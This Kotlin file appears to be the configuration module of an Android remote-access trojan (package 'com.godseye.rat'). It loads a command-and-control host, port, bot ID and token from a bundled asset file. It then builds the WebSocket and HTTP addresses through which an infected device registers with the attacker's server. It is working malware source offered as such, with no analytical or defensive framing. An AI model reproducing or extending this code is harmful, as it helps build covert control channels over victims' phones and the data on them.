package com.godseye.rat

import android.content.Context
import org.json.JSONObject

object Config {
    var host: String      = ""
    var port: Int         = 26720
    var botId: String     = ""
    var genId: String     = ""
    var tokenHash: String = ""
    var scheme: String    = "ws"
    var wsPath: String    = "/ws"

    /** Call once before starting RatService. Safe to call multiple times. */
    fun load(ctx: Context) {
        try {
            val txt = ctx.assets.open("config.json").bufferedReader().use { it.readText() }
            val j   = JSONObject(txt)
            host      = j.optString("c2_host",     "")
            port      = j.optInt  ("c2_port",      26720)
            botId     = j.optString("bot_id",      "")
            genId     = j.optString("gen_id",      "")
            tokenHash = j.optString("token_hash",  "")
            scheme    = j.optString("scheme",      "ws")
            wsPath    = j.optString("path",        "/ws")
        } catch (_: Throwable) { }
    }

    fun wsUrl(): String =
        "$scheme://$host:$port$wsPath?bot=$botId&gen=$genId&tok=$tokenHash"

    fun httpBase(): String = "http://$host:$port"

    fun ready(): Boolean = host.isNotBlank() && port > 0
}
